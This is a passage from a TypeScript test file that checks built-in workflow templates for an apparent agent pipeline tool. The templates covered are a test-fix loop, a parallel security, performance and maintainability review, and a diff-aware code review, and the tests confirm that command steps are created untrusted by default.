    expect(loop.steps?.[0]?.prompt).toContain(`{{steps.${loop.steps?.[1]?.id}.output}}`)
    expect(loop.steps?.[1]).toMatchObject({ command: 'npm test', allowFailure: true })
  })

  it('ships the parallel review: three reviewers in a group, then a synthesis step', () => {
    const t = TEMPLATES.find((x) => x.name === 'Parallel review')!
    const group = t.steps[0]!
    expect(group.kind).toBe('parallel')
    expect(group.steps?.map((s) => s.id)).toEqual(['security', 'performance', 'maintainability'])
    expect(t.steps[1]?.prompt).toContain(`{{steps.${group.id}.output}}`)
  })

  it('code review uses {{diff}} next to {{files}}', () => {
    const t = TEMPLATES.find((x) => x.id === 'review')!
    for (const id of ['correctness', 'design']) {
      const prompt = t.steps.find((s) => s.id === id)!.prompt
      expect(prompt).toContain('{{files}}')
      expect(prompt).toContain('{{diff}}')
    }
  })

  it('creates factories from the new templates with the command steps untrusted', async () => {
    const { api } = await setup()
    const created = await api.factories.createFromTemplate('test-fix', undefined, await testProject(api))
    expect(created.trustCommands).toBeUndefined()
    expect(walk(created.steps).filter((s) => s.kind === 'command')).toHaveLength(2)
    expect((await api.factories.createFromTemplate('parallel-review', undefined, await testProject(api))).steps[0]?.steps).toHaveLength(3)
  })
})
